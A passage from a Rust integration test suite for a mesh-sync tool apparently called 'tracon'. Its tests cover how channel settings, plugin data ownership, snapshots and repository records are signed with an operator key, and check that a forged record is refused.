                    checks: Some(list),
                    ..Default::default()
                }),
            }
            Ok::<_, String>(())
        })
    };
    // The channel owns orbit, and both nodes run it with `make`.
    set_checks(&a, &["make"]).unwrap();
    tracon::repo_records::share(a.client.config(), &a.store, orbit, "personal").unwrap();
    a.client.send_signed_records();
    a.client.drain_once().await.unwrap();
    b.client.pull_once().await.unwrap();
    assert_eq!(checks(&b), Some(vec!["make".to_string()]));

    // B, without the key, changes it: sent to A, and nothing signed.
    assert!(bundle::drop_key().unwrap());
    set_checks(&b, &["just check"]).unwrap();
    assert_eq!(checks(&b), Some(vec!["make".to_string()]));
    assert_eq!(b.client.send_edits_at(now_ms(), false), 1, "sent to A");
    assert_eq!(
        b.client.send_edits_at(now_ms(), false),
        0,
        "and not again unchanged"
    );
    b.client.drain_once().await.unwrap();
    bundle::write_key(&signing).unwrap();
    a.client.pull_once().await.unwrap();
    assert_eq!(
        checks(&a),
        Some(vec!["make".to_string()]),
        "not until confirmed"
    );
    let waiting = tracon::repo_migration::waiting(&a.store);
    assert_eq!(waiting.len(), 1, "{waiting:?}");
    assert_eq!(
        waiting[0]["why"],
        "changed on a node without the operator key"
    );
    let edit = &waiting[0]["proposals"][0];
    assert_eq!(edit["node"], b.id.node_id());
    assert_eq!(edit["edit"], true);
    assert_eq!(edit["entry"]["checks"][0], "just check");
    // #1655: the home queue lists it on the node that holds the key, and
    // nowhere else.
    let home = tracon::notify::records_waiting(&a.store);
    assert_eq!(home["holds_operator_key"], true);
    assert_eq!(home["repos"][0]["repo"], waiting[0]["repo"], "{home}");
    assert!(bundle::drop_key().unwrap());
    let off = tracon::notify::records_waiting(&a.store);
    assert_eq!(off["repos"], serde_json::json!([]), "{off}");
    bundle::write_key(&signing).unwrap();

    // Declined: nothing is signed, and it no longer waits.
    tracon::repo_migration::decline(&a.store, orbit, &b.id.node_id()).unwrap();
    assert!(tracon::repo_migration::waiting(&a.store).is_empty());
    assert_eq!(a.client.send_signed_records(), 0);

    // A newer change waits again; confirmed, it is the channel's, and B's
    // change is settled.
    assert!(bundle::drop_key().unwrap());
    set_checks(&b, &["just check", "make lint"]).unwrap();
    assert_eq!(b.client.send_edits_at(now_ms(), false), 1);
    b.client.drain_once().await.unwrap();
    bundle::write_key(&signing).unwrap();
    a.client.pull_once().await.unwrap();
    assert_eq!(tracon::repo_migration::waiting(&a.store).len(), 1);
    tracon::repo_migration::resolve(
        a.client.config(),
        &a.store,
        orbit,
        Some(&b.id.node_id()),
        "personal",
    )
    .unwrap();
    assert!(tracon::repo_migration::waiting(&a.store).is_empty());
    let confirmed = Some(vec!["just check".to_string(), "make lint".to_string()]);
    assert_eq!(checks(&a), confirmed);
    assert_eq!(a.client.send_signed_records(), 1);
    a.client.drain_once().await.unwrap();
    b.client.pull_once().await.unwrap();
    assert_eq!(checks(&b), confirmed);
    assert!(
        tracon::repo_records::pending_edits(&b.store).is_empty(),
        "the record settled B's change"
    );
}

/// Where the operator key is pinned, a channel's shared bindings are its
/// signed record: the node that holds the key signs the ones it holds, a
/// change follows as a newer record and reaches the other members with
/// their own bindings kept, a key handoff no longer changes them, and a
/// record the pinned key did not sign is refused.
#[tokio::test]
async fn a_channels_bindings_are_its_signed_record_and_a_handoff_no_longer_changes_them() {
    use tracon::policy::bundle;
    state::isolate();
    let (a, b) = pair().await;
    let (signing, _) = bundle::generate_key();
    bundle::write_key(&signing).unwrap();
    b.client.refresh_members().await.unwrap();
    let bindings = |node: &Node| -> serde_json::Value {
        serde_json::from_str(
            &node
                .store
                .channel_get("personal")
                .unwrap()
                .unwrap()
                .bindings_json,
        )
        .unwrap()
    };
    let put = |node: &Node, value: serde_json::Value| {
        let row = node.store.channel_get("personal").unwrap().unwrap();
        node.store
            .channel_put("personal", &row.keyring, &value.to_string())
            .unwrap();
    };
    put(&a, serde_json::json!({ "budget_usd": 3 }));
    put(&b, serde_json::json!({ "budget_usd": 3, "notify": true }));

    // A holds the key: its bindings become the channel's record.
    a.client.repo_tick_at(now_ms());
    assert!(tracon::channel_settings::governed(&a.store, "personal"));
    a.client.drain_once().await.unwrap();
    b.client.pull_once().await.unwrap();
    assert!(tracon::channel_settings::governed(&b.store, "personal"));

    // A change where the key is reaches B, which keeps its own.
    let record = tracon::channel_settings::set_shared(
        &a.store,
        "personal",
        &serde_json::json!({ "budget_usd": 7, "notify": false }),
    )
    .unwrap();
    assert_eq!(bindings(&a)["budget_usd"], 7);
    assert!(
        bindings(&a).get("notify").is_none(),
        "A's own is not the channel's"
    );
    a.client.config().recorded.send_settings(vec![record]);
    assert_eq!(a.client.send_settings(), 1);
    a.client.drain_once().await.unwrap();
    b.client.pull_once().await.unwrap();
    assert_eq!(
        bindings(&b),
        serde_json::json!({ "budget_usd": 7, "notify": true })
    );

    // A key handoff's bindings no longer change a channel with a record.
    let keyring = proto::keyring::Keyring::from_bytes(
        &b.store.channel_get("personal").unwrap().unwrap().keyring,
    )
    .unwrap();
    let outcome = tracon::mesh::enroll::apply_peer_key_handoff(
        &b.store,
        &b.id.node_id(),
        &a.id.node_id(),
        &[proto::frame::ChannelHandoff {
            name: "personal".into(),
            keyring,
            bindings_json: serde_json::json!({ "budget_usd": 1000 }).to_string(),
        }],
    );
    assert_eq!(outcome.applied, vec!["personal".to_string()]);
    assert_eq!(bindings(&b)["budget_usd"], 7);

    // A record the pinned key did not sign is refused.
    let (other, _) = bundle::generate_key();
    let value = r#"{"budget_usd":1000}"#;
    let issued_ms = now_ms() + 60_000;
    let message = proto::setting_record::message("personal", "bindings", issued_ms, Some(value));
    let forged = proto::setting_record::SettingRecord {
        channel: "personal".into(),
        key: "bindings".into(),
        issued_ms,
        value: Some(value.into()),
        sig_hex: hex::encode(ed25519_dalek::Signer::sign(&other, message.as_bytes()).to_bytes()),
    };
    a.client
        .enqueue(
            "personal",
            None,
            &Payload::SettingRecords {
                records: vec![forged],
            },
        )
        .unwrap();
    a.client.drain_once().await.unwrap();
    b.client.pull_once().await.unwrap();
    assert_eq!(bindings(&b)["budget_usd"], 7);
    let refusal = b.client.snapshot().last_refusal.unwrap_or_default();
    assert!(refusal.contains("did not sign it"), "{refusal}");
}

/// Which plugins the mesh runs is its own record, on `@mesh`: signed where
/// the key is, kept by every member, and sent again beside the heartbeat
/// for a node that was away.
#[tokio::test]
async fn the_mesh_plugin_record_reaches_every_member() {
    use tracon::plugin_records::{held, key, Pin};
    use tracon::policy::bundle;
    state::isolate();
    let (a, b) = pair().await;
    let (signing, _) = bundle::generate_key();
    bundle::write_key(&signing).unwrap();
    let pin = Pin {
        repo: "cosmicspork/hours".into(),
        tag: "v0.4.0".into(),
        version: "0.4.0".into(),
        checksums_sha256: "ab".repeat(32),
    };
    let record = tracon::channel_settings::sign(
        &a.store,
        MESH_CHANNEL,
        &key("hours"),
        Some(serde_json::to_string(&pin).unwrap()),
    )
    .unwrap();
    a.client.config().recorded.send_settings(vec![record]);
    a.client.send_settings();
    a.client.drain_once().await.unwrap();
    b.client.pull_once().await.unwrap();
    let (_, kept) = held(&b.store, "hours").expect("B keeps the mesh's record");
    assert_eq!(kept, Some(pin.clone()));

    // Removed where the key is: B's record says so too, and a node that
    // missed it learns it from the next resend.
    let removal =
        tracon::channel_settings::sign(&a.store, MESH_CHANNEL, &key("hours"), None).unwrap();
    assert!(removal.issued_ms > 0);
    a.client.send_mesh_settings();
    a.client.drain_once().await.unwrap();
    b.client.pull_once().await.unwrap();
    assert_eq!(held(&b.store, "hours").unwrap().1, None);
}

/// Which node owns a replicated plugin's data on a channel is the
/// channel's record (#1303): named once where the key is, for a plugin
/// that opts in and a node holding the channel, and kept by every member.
#[tokio::test]
async fn a_plugins_owner_is_named_once_and_reaches_every_member() {
    use tracon::plugin::manifest::Manifest;
    use tracon::plugin_owner::{owner_of, set};
    use tracon::policy::bundle;
    use tracon::store::plugins::{Build, Pending};
    state::isolate();
    let (a, b) = pair().await;
    let (signing, _) = bundle::generate_key();
    bundle::write_key(&signing).unwrap();
    a.client.refresh_members().await.unwrap();
    let cfg = a.client.config().clone();
    let install = |replica: bool| {
        let text = format!(
            "name = \"hours\"\nversion = \"0.1.0\"\ncontract = 1\nexec = [\"bin/hours\"]\n{}\n[[tool]]\nname = \"log\"\nhint = \"write\"\n{}",
            if replica {
                "replica = \"snapshot\"\nexport = [\"bin/hours\", \"export\"]\ndata_schema = 1\n"
            } else {
                ""
            },
            if replica { "replica = \"queue\"\n" } else { "" },
        );
        let pending = Pending {
            build: Build {
                version: "0.1.0".into(),
                digest: "d".repeat(64),
                tree_digest: "t".repeat(64),
                manifest: Manifest::parse(&text).unwrap(),
            },
            approval_id: format!("card-{replica}"),
            tag: None,
            changelog: None,
        };
        a.store
            .plugin_stage_pending("hours", "cosmicspork/hours", &pending)
            .unwrap();
        a.store
            .plugin_activate_pending("hours", &pending.approval_id)
            .unwrap()
            .unwrap();
    };
    let owner = b.id.node_id();

    install(false);
    let error = set(&cfg, &a.store, "personal", "hours", &owner).unwrap_err();
    assert!(error.contains("keeps its data on each node"), "{error}");

    install(true);
    let error = set(&cfg, &a.store, "personal", "hours", &"c".repeat(64)).unwrap_err();
    assert!(error.contains("does not hold channel personal"), "{error}");
    let record = set(&cfg, &a.store, "personal", "hours", &owner).unwrap();
    let error = set(&cfg, &a.store, "personal", "hours", &a.id.node_id()).unwrap_err();
    assert!(error.contains("already has an owner"), "{error}");

    cfg.recorded.send_settings(vec![record]);
    a.client.send_settings();
    a.client.drain_once().await.unwrap();
    b.client.pull_once().await.unwrap();
    assert_eq!(owner_of(&b.store, "personal", "hours"), Some(owner));
}

/// A replicated plugin's owner exports its data and sends it in pieces on
/// the channel; the other node keeps it whole as its read copy, and takes
/// none from a node the record does not name (#1303).
#[tokio::test]
async fn the_owners_snapshot_becomes_the_other_nodes_read_copy() {
    use std::os::unix::fs::PermissionsExt as _;
    use tracon::config::Config;
    use tracon::plugin::manifest::Manifest;
    use tracon::plugin_snapshot::{copy_dir, copy_of, receive, take, Received};
    use tracon::policy::bundle;
    use tracon::store::plugins::{Build, Pending};
    state::isolate();
    let (a, b) = pair().await;
    let (signing, _) = bundle::generate_key();
    bundle::write_key(&signing).unwrap();
    a.client.refresh_members().await.unwrap();
    let cfg = a.client.config().clone();
    let manifest = Manifest::parse(
        "name = \"hours\"\nversion = \"0.1.0\"\ncontract = 1\nexec = [\"bin/hours\", \"serve\"]\nreplica = \"snapshot\"\nexport = [\"bin/hours\", \"export\"]\ndata_schema = 2\n\n[[tool]]\nname = \"log\"\nhint = \"write\"\nreplica = \"queue\"\n",
    )
    .unwrap();
    let digest = "d".repeat(64);
    let pending = Pending {
        build: Build {
            version: "0.1.0".into(),
            digest: digest.clone(),
            tree_digest: "t".repeat(64),
            manifest,
        },
        approval_id: "card".into(),
        tag: None,
        changelog: None,
    };
    a.store
        .plugin_stage_pending("hours", "cosmicspork/hours", &pending)
        .unwrap();
    a.store
        .plugin_activate_pending("hours", "card")
        .unwrap()
        .unwrap();
    let state_dir = Config::state_dir();
    let build = tracon::plugin::install::build_dir(&state_dir, "hours", "0.1.0", &digest);
    std::fs::create_dir_all(build.join("bin")).unwrap();
    let program = build.join("bin/hours");
    std::fs::write(
        &program,
        "#!/bin/sh\n[ \"$1\" = export ] || exit 2\nshift\nwhile [ $# -gt 0 ]; do case \"$1\" in --data) data=$2; shift 2;; --out) out=$2; shift 2;; *) exit 3;; esac; done\ncp -R \"$data/.\" \"$out/\"\necho exported >&2\necho '{\"schema\": 2}'\n",
    )
    .unwrap();
    std::fs::set_permissions(&program, std::fs::Permissions::from_mode(0o755)).unwrap();
    let data = tracon::plugin::supervisor::data_dir(&state_dir, "hours", "personal").unwrap();
    std::fs::write(data.join("hours.json"), b"[{\"h\": 3}]").unwrap();

    let record =
        tracon::plugin_owner::set(&cfg, &a.store, "personal", "hours", &a.id.node_id()).unwrap();
    cfg.recorded.send_settings(vec![record]);
    a.client.send_settings();
    a.client.drain_once().await.unwrap();
    b.client.pull_once().await.unwrap();

    let taken = take(&state_dir, &a.store, "hours", "personal")
        .await
        .unwrap();
    assert_eq!(taken.schema, 2);
    for piece in taken.pieces("hours") {
        a.client.enqueue("personal", None, &piece).unwrap();
    }
    a.client.drain_once().await.unwrap();
    b.client.pull_once().await.unwrap();
    let copy = copy_of(&b.store, "personal", "hours").expect("B keeps the owner's snapshot");
    assert_eq!(copy.sha256, taken.sha256);
    assert_eq!(copy.schema, 2);
    assert_eq!(copy.from, a.id.node_id());
    let held = copy_dir(&state_dir, "hours", "personal", &copy.sha256);
    assert_eq!(
        std::fs::read(held.join("hours.json")).unwrap(),
        b"[{\"h\": 3}]"
    );

    // A node the record does not name sends nothing B keeps.
    let error = receive(
        &state_dir,
        &b.store,
        &b.id.node_id(),
        &"e".repeat(64),
        "personal",
        &taken.pieces("hours")[0],
        now_ms(),
    )
    .unwrap_err();
    assert!(error.contains("does not own"), "{error}");
    assert_eq!(
        receive(
            &state_dir,
            &b.store,
            &b.id.node_id(),
            &a.id.node_id(),
            "personal",
            &taken.pieces("hours")[0],
            now_ms(),
        )
        .unwrap(),
        Received::Held,
        "the same snapshot again changes nothing"
    );
}

/// A plugin's data moves (#1303): the record names the new owner and the
/// old owner's last snapshot, which the new owner takes even when it
/// arrives after the record, and starts from as its own data. Until it
/// arrives, the new owner answers neither reads nor writes.
#[tokio::test]
async fn a_moved_plugins_data_starts_from_the_old_owners_last_snapshot() {
    use std::os::unix::fs::PermissionsExt as _;
    use tracon::config::Config;
    use tracon::plugin::manifest::Manifest;
    use tracon::plugin_snapshot::{copy_of, role, take, Role};
    use tracon::policy::bundle;
    use tracon::store::plugins::{Build, Pending};
    state::isolate();
    let (a, b) = pair().await;
    let (signing, _) = bundle::generate_key();
    bundle::write_key(&signing).unwrap();
    a.client.refresh_members().await.unwrap();
    let cfg = a.client.config().clone();
    let manifest = Manifest::parse(
        "name = \"hours\"\nversion = \"0.1.0\"\ncontract = 1\nexec = [\"bin/hours\", \"serve\"]\nreplica = \"snapshot\"\nexport = [\"bin/hours\", \"export\"]\ndata_schema = 1\n\n[[tool]]\nname = \"log\"\nhint = \"write\"\nreplica = \"queue\"\n",
    )
    .unwrap();
    let digest = "d".repeat(64);
    let pending = Pending {
        build: Build {
            version: "0.1.0".into(),
            digest: digest.clone(),
            tree_digest: "t".repeat(64),
            manifest,
        },
        approval_id: "card".into(),
        tag: None,
        changelog: None,
    };
    for store in [&a.store, &b.store] {
        store
            .plugin_stage_pending("hours", "cosmicspork/hours", &pending)
            .unwrap();
        store
            .plugin_activate_pending("hours", "card")
            .unwrap()
            .unwrap();
    }
    let state_dir = Config::state_dir();
    let build = tracon::plugin::install::build_dir(&state_dir, "hours", "0.1.0", &digest);
    std::fs::create_dir_all(build.join("bin")).unwrap();
    let program = build.join("bin/hours");
    std::fs::write(
        &program,
        "#!/bin/sh\n[ \"$1\" = export ] || exit 2\nshift\nwhile [ $# -gt 0 ]; do case \"$1\" in --data) data=$2; shift 2;; --out) out=$2; shift 2;; *) exit 3;; esac; done\ncp -R \"$data/.\" \"$out/\"\necho '{\"schema\": 1}'\n",
    )
    .unwrap();
    std::fs::set_permissions(&program, std::fs::Permissions::from_mode(0o755)).unwrap();
    let data = tracon::plugin::supervisor::data_dir(&state_dir, "hours", "personal").unwrap();
    std::fs::write(data.join("hours.json"), b"[{\"h\": 3}]").unwrap();
    let (old, new) = (a.id.node_id(), b.id.node_id());

    // No owner yet: there is nothing to move.
    let error =
        tracon::plugin_move::start(&cfg, &a.store, Some(&a.client), "personal", "hours", &new)
            .unwrap_err();
    assert!(error.contains("no owner"), "{error}");
    let record = tracon::plugin_owner::set(&cfg, &a.store, "personal", "hours", &old).unwrap();
    cfg.recorded.send_settings(vec![record]);
    a.client.send_settings();
    a.client.drain_once().await.unwrap();
    b.client.pull_once().await.unwrap();

    // A's last snapshot; then the record naming B, which B has first.
    let taken = take(&state_dir, &a.store, "hours", "personal")
        .await
        .unwrap();
    let record = tracon::plugin_owner::sign(
        &a.store,
        "personal",
        "hours",
        &new,
        Some(tracon::plugin_owner::From {
            node: old.clone(),
            snapshot: taken.sha256.clone(),
        }),
    )
    .unwrap();
    // A signed it, which A looks at again for itself; what B does is next.
    tracon::plugin_owner::take_reconsidered();
    cfg.recorded.send_settings(vec![record]);
    a.client.send_settings();
    a.client.drain_once().await.unwrap();
    b.client.pull_once().await.unwrap();
    // Both nodes share one state directory here, so B's data directory is
    // A's: what it holds now is not what moved.
    std::fs::write(data.join("hours.json"), b"stale").unwrap();
    assert_eq!(
        role(&state_dir, &b.store, &new, "hours", "personal"),
        Role::Arriving { from: old.clone() }
    );

    // The record told B to look at its role again (#1393).
    assert!(tracon::plugin_owner::take_reconsidered()
        .contains(&("hours".to_string(), "personal".to_string())));

    for piece in taken.pieces("hours") {
        a.client.enqueue("personal", None, &piece).unwrap();
    }
    a.client.drain_once().await.unwrap();
    b.client.pull_once().await.unwrap();
    // So did the snapshot arriving after it: what follows the role looks
    // again, takes the data in, and a read-copy instance restarts on it.
    assert!(tracon::plugin_owner::take_reconsidered()
        .contains(&("hours".to_string(), "personal".to_string())));
    assert_eq!(
        role(&state_dir, &b.store, &new, "hours", "personal"),
        Role::Owner
    );
    assert_eq!(
        std::fs::read(data.join("hours.json")).unwrap(),
        b"[{\"h\": 3}]",
        "B starts from A's last snapshot"
    );
    assert!(
        copy_of(&b.store, "personal", "hours").is_none(),
        "the copy it came from is gone"
    );
    std::fs::write(data.join("hours.json"), b"[{\"h\": 4}]").unwrap();
    assert_eq!(
        role(&state_dir, &b.store, &new, "hours", "personal"),
        Role::Owner
    );
    assert_eq!(
        std::fs::read(data.join("hours.json")).unwrap(),
        b"[{\"h\": 4}]",
        "taken once"
    );
}

/// A queueable write made off the owner while it is away is answered
/// `queued` with an operation id, and goes to the owner in a frame sealed
/// to it; a write that needs the owner is refused and nothing is sent
/// (#1303).
#[tokio::test]
async fn a_write_off_the_owner_waits_for_it_or_is_refused() {
    use tracon::plugin_writes::{forward, op_of, Write};
    state::isolate();
    let (a, b) = pair().await;
    a.client.refresh_members().await.unwrap();
    let owner = b.id.node_id();
    assert!(
        !a.client.peer_reachable(&owner),
        "B has not been heard from"
    );
    let args = json!({ "hours": 3 });
    let write = |queueable| Write {
        plugin: "hours",
        tool: "log",
        channel: "personal",
        arguments: &args,
        session: Some("s1".into()),
        harness: Some("claude".into()),
        owner: &owner,
        owner_name: "home",
        queueable,
    };
    let refused = forward(&a.client, &a.store, write(false))
        .await
        .unwrap_err();
    assert!(refused.contains("needs node home"), "{refused}");
    assert!(refused.contains("it is away"), "{refused}");

    let queued = forward(&a.client, &a.store, write(true)).await.unwrap();
    let said: serde_json::Value =
        serde_json::from_str(queued["content"][0]["text"].as_str().unwrap()).unwrap();
    assert_eq!(said["state"], "queued");
    let op = op_of(&a.store, said["operation_id"].as_str().unwrap()).unwrap();
    assert_eq!(
        (op.state.as_str(), op.queued, op.owner.as_str()),
        ("sent", true, owner.as_str())
    );
    assert!(said["note"]
        .as_str()
        .unwrap()
        .contains("plugin_write_status"));

    // The status tool reports it to callers on the channel it was sent from.
    use tracon::mcp::{plugin_ops, CallContext};
    let id = json!({ "operation_id": op.op_id });
    let status =
        plugin_ops::call(&a.store, &CallContext::session("s1", "personal", "n1"), &id).unwrap();
    assert_eq!(
        (status["state"].as_str(), status["tool"].as_str()),
        (Some("sent"), Some("hours__log"))
    );
    let elsewhere =
        plugin_ops::call(&a.store, &CallContext::session("s2", "work", "n1"), &id).unwrap_err();
    assert!(elsewhere.contains("no write"), "{elsewhere}");
    assert_eq!(
        a.client.drain_once().await.unwrap(),
        1,
        "one frame, to the owner"
    );
}

/// Manifest items were each node's own, so nodes may disagree. One a
/// node without the key held that no record says is sent to the holder
/// and signed when nothing disagrees; one the channel's first record
/// overwrote there waits for the operator, who picks which the channel
/// keeps. Both nodes read the one state directory, so "B does not hold the
/// key" is the private half removed while B acts.
#[tokio::test]
async fn manifest_items_that_differ_between_nodes_wait_for_the_operator() {
    use tracon::policy::bundle;
    state::isolate();
    let (a, b) = pair().await;
    let (signing, _) = bundle::generate_key();
    bundle::write_key(&signing).unwrap();
    a.client.refresh_members().await.unwrap();
    b.client.refresh_members().await.unwrap();
    b.store
        .set_node_holds_operator_key(&a.id.node_id(), true)
        .unwrap();
    let cfg = a.client.config().clone();
    let body = |node: &Node, name: &str| {
        node.store
            .manifest_items("personal")
            .unwrap()
            .into_iter()
            .find(|item| item.name == name)
            .map(|item| item.body)
    };

    // A signs its style; B held another, and one A does not have.
    a.store
        .manifest_put_text("personal", "instruction", "style", "be brief")
        .unwrap();
    tracon::channel_settings::publish_manifest(&cfg, &a.store, "personal", "instruction", "style")
        .unwrap();
    b.store
        .manifest_put_text("personal", "instruction", "style", "be terse")
        .unwrap();
    b.store
        .manifest_put_text("personal", "instruction", "tests", "run them")
        .unwrap();
    a.client.send_settings();
    a.client.drain_once().await.unwrap();
    assert!(bundle::drop_key().unwrap());
    b.client.pull_once().await.unwrap();
    assert_eq!(body(&b, "style").as_deref(), Some("be brief"));

    // B proposes both to A: its own item, and the style the record took.
    assert_eq!(b.client.send_setting_proposals_at(now_ms()), 1);
    assert_eq!(
        b.client.send_setting_proposals_at(now_ms()),
        0,
        "not again unchanged"
    );
    b.client.drain_once().await.unwrap();
    bundle::write_key(&signing).unwrap();
    a.client.pull_once().await.unwrap();
    assert_eq!(
        body(&a, "tests").as_deref(),
        Some("run them"),
        "nothing disagreed, so it is the channel's"
    );
    let waiting = tracon::channel_settings::waiting(&a.store);
    assert_eq!(waiting.len(), 1, "{waiting:?}");
    assert_eq!(waiting[0]["key"], "manifest/instruction/style");
    assert_eq!(waiting[0]["why"], "differs from what the channel holds");
    assert_eq!(waiting[0]["proposals"][0]["node"], b.id.node_id());
    assert_eq!(waiting[0]["proposals"][0]["value"]["body"], "be terse");

    // The operator keeps B's: signed, the same on both, and nothing waits.
    let record = tracon::channel_settings::resolve(
        &a.store,
        "personal",
        "manifest/instruction/style",
        Some(&b.id.node_id()),
    )
    .unwrap()
    .unwrap();
    assert!(tracon::channel_settings::waiting(&a.store).is_empty());
    assert_eq!(body(&a, "style").as_deref(), Some("be terse"));
    cfg.recorded.send_settings(vec![record]);
    a.client.send_settings();
    a.client.drain_once().await.unwrap();
    assert!(bundle::drop_key().unwrap());
    b.client.pull_once().await.unwrap();
    assert_eq!(body(&b, "style").as_deref(), Some("be terse"));
    assert!(
        tracon::channel_settings::own_proposals(&b.store).is_empty(),
        "B's proposals are settled"
    );
    bundle::write_key(&signing).unwrap();
}

/// A channel's launch manifest items and its channel-wide grants (the
/// fetch allow list among them) are its signed records too: made, changed,
/// removed or revoked where the key is, the same on every node of the
/// channel. A grant for one session stays the node's.
#[tokio::test]
async fn a_channels_manifest_and_grants_follow_the_key_to_every_node() {
    use tracon::policy::bundle;
    state::isolate();
    let (a, b) = pair().await;
    let (signing, _) = bundle::generate_key();
    bundle::write_key(&signing).unwrap();
    let cfg = a.client.config().clone();
    let sync = || async {
        a.client.send_settings();
        a.client.drain_once().await.unwrap();
        b.client.pull_once().await.unwrap();
    };

    a.store
        .manifest_put_text("personal", "instruction", "style", "be brief")
        .unwrap();
    tracon::channel_settings::publish_manifest(&cfg, &a.store, "personal", "instruction", "style")
        .unwrap();
    let grant = |id: &str, session: Option<&str>| tracon::store::AuthorityGrantRow {
        id: id.into(),
        action: "fetch".into(),
        verdict: "allow".into(),
        target: "https://docs.example/*".into(),
        channel: "personal".into(),
        session_id: session.map(str::to_string),
        revision: None,
        expires_ms: None,
        revoked_ms: None,
        reason: "test".into(),
        created_ms: now_ms(),
    };
    a.store
        .authority_grant_insert(&grant("g-chan", None))
        .unwrap();
    a.store
        .authority_grant_insert(&grant("g-session", Some("s1")))
        .unwrap();
    tracon::channel_settings::publish_grant(&cfg, &a.store, "g-chan").unwrap();
    tracon::channel_settings::publish_grant(&cfg, &a.store, "g-session").unwrap();
    sync().await;
    let items = b.store.manifest_items("personal").unwrap();
    assert_eq!(items.len(), 1, "{items:?}");
    assert_eq!(items[0].body, "be brief");
    assert!(b.store.authority_grant("g-chan").unwrap().is_some());
    assert!(
        b.store.authority_grant("g-session").unwrap().is_none(),
        "a session's grant is its node's"
    );

    // Changed, removed and revoked where the key is: the same on B.
    a.store
        .manifest_put_text("personal", "instruction", "style", "be briefer")
        .unwrap();
    tracon::channel_settings::publish_manifest(&cfg, &a.store, "personal", "instruction", "style")
        .unwrap();
    sync().await;
    assert_eq!(
        b.store.manifest_items("personal").unwrap()[0].body,
        "be briefer"
    );
    a.store
        .manifest_remove("personal", "instruction", "style")
        .unwrap();
    tracon::channel_settings::publish_manifest(&cfg, &a.store, "personal", "instruction", "style")
        .unwrap();
    a.store.authority_grant_revoke("g-chan").unwrap();
    tracon::channel_settings::publish_grant(&cfg, &a.store, "g-chan").unwrap();
    sync().await;
    assert!(b.store.manifest_items("personal").unwrap().is_empty());
    assert!(b
        .store
        .authority_grant("g-chan")
        .unwrap()
        .unwrap()
        .revoked_ms
        .is_some());

    // Without the key, a change to them is refused.
    assert!(bundle::drop_key().unwrap());
    let refused = match tracon::channel_settings::writer(b.client.config(), &b.store, "personal") {
        Err(why) => why,
        Ok(_) => panic!("a node without the key may not change them"),
    };
    assert!(refused.contains("operator key"), "{refused}");
}

/// How a node's builds of a channel's repository stand reaches the other
/// nodes of the channel, each kept as the sender's; one about a repository
/// another channel owns is dropped.
#[tokio::test]
async fn a_nodes_build_state_for_a_channels_repository_reaches_the_channel() {
    use tracon::policy::bundle;
    state::isolate();
    let (a, b) = pair().await;
    let (signing, _) = bundle::generate_key();
    bundle::write_key(&signing).unwrap();
    let orbit = "github.com/acme/orbit";
    tracon::config::edit::update_repos(a.client.config(), &a.store, "test", |entries| {
        entries.push(tracon::config::Repo {
            path: orbit.into(),
            checks: Some(vec!["make".into()]),
            ..Default::default()
        });
        Ok::<_, String>(())
    })
    .unwrap();
    let record =
        tracon::repo_records::share(a.client.config(), &a.store, orbit, "personal").unwrap();
    a.client.send_signed_records();
    a.client.drain_once().await.unwrap();
    b.client.pull_once().await.unwrap();

    let build = |state: &str, at_ms: i64| proto::repo_record::RepoBuild {
        repo: orbit.into(),
        issued_ms: record.issued_ms,
        state: state.into(),
        step: (state == "failed").then(|| "snapshot".to_string()),
        error: (state == "failed").then(|| "prepare exited 1".to_string()),
        at_ms,
    };
    a.client
        .config()
        .recorded
        .say("personal".into(), build("rebuilding", 1));
    a.client
        .config()
        .recorded
        .say("personal".into(), build("failed", 2));
    assert_eq!(
        a.client.send_builds(),
        1,
        "only the latest for each repository"
    );
    a.client.drain_once().await.unwrap();
    b.client.pull_once().await.unwrap();
    let a_id = a.client.node_id();
    let held = b.store.repo_build_get(orbit, &a_id).unwrap().unwrap();
    assert_eq!(held.channel, "personal");
    assert_eq!(held.build, build("failed", 2));

    // An older word is not kept over a newer one.
    b.store
        .repo_build_put(&a_id, "personal", &build("built", 1))
        .unwrap();
    assert_eq!(
        b.store
            .repo_build_get(orbit, &a_id)
            .unwrap()
            .unwrap()
            .build
            .state,
        "failed"
    );

    // One on a channel that does not own the repository is dropped, and one
    // whose state the node does not know.
    assert!(tracon::repo_rebuild::receivable(
        &b.store,
        "personal",
        &build("built", 3)
    ));
    assert!(!tracon::repo_rebuild::receivable(
        &b.store,
        "work",
        &build("built", 3)
    ));
    assert!(!tracon::repo_rebuild::receivable(
        &b.store,
        "personal",
        &build("done", 3)
    ));
}

/// A node without the operator key sends its `[[repo]]` entries to one that
/// holds it; one no channel could be told for waits for the operator there,
/// whose choice reaches the proposer as a record and settles its own entry.
/// Both nodes read the one state directory, so "B does not hold the key" is
/// the private half removed while B acts, and written back for A.
#[tokio::test]
async fn a_nodes_own_repository_entry_is_proposed_to_the_key_and_settled_by_the_operators_choice() {
    use tracon::config::Repo;
    use tracon::policy::bundle;
    state::isolate();
    let (a, b) = pair().await;
    let (signing, _) = bundle::generate_key();
    bundle::write_key(&signing).unwrap();
    let orbit = "github.com/acme/orbit";
    a.client.refresh_members().await.unwrap();
    b.client.refresh_members().await.unwrap();
    b.store
        .set_node_holds_operator_key(&a.id.node_id(), true)
        .unwrap();
    b.client.config().live_repo.set(vec![Repo {
        path: orbit.into(),
        checks: Some(vec!["beta's".into()]),
        ..Default::default()
    }]);

    assert!(bundle::drop_key().unwrap());
    assert_eq!(b.client.repo_tick_at(now_ms()), 1, "sent to A");
    assert_eq!(
        b.client.repo_tick_at(now_ms()),
        0,
        "and not again unchanged"
    );
    b.client.drain_once().await.unwrap();
    bundle::write_key(&signing).unwrap();
    a.client.pull_once().await.unwrap();
    // B is in two ordinary channels, and so is A: no channel can be told.
    let waiting = tracon::repo_migration::waiting(&a.store);
    assert_eq!(waiting.len(), 1, "{waiting:?}");
    assert_eq!(waiting[0]["why"], "no channel could be told");
    assert_eq!(waiting[0]["proposals"][0]["node"], b.id.node_id());

    tracon::repo_migration::resolve(
        a.client.config(),
        &a.store,
        orbit,
        Some(&b.id.node_id()),
        "personal",
    )
    .unwrap();
    assert_eq!(a.client.send_signed_records(), 1);
    a.client.drain_once().await.unwrap();
    b.client.pull_once().await.unwrap();
    let cfg = b.client.config();
    assert!(
        cfg.file_repos().is_empty(),
        "the channel settled B's own entry"
    );
    let entry = cfg
        .repos()
        .iter()
        .find(|e| e.path == std::path::Path::new(orbit))
        .cloned()
        .unwrap();
    assert_eq!(entry.checks, Some(vec!["beta's".to_string()]));
}

/// A channel a node does not hold is still shown there (#1297): its owner
/// copies the session rows and cards onto `@mesh` for the members that do
/// not hold it, which mirror them under the channel without its key, and
/// read nothing else of it. A channel every member holds gets no copy.
#[tokio::test]
async fn a_channel_a_node_does_not_hold_is_shown_there_without_its_key() {
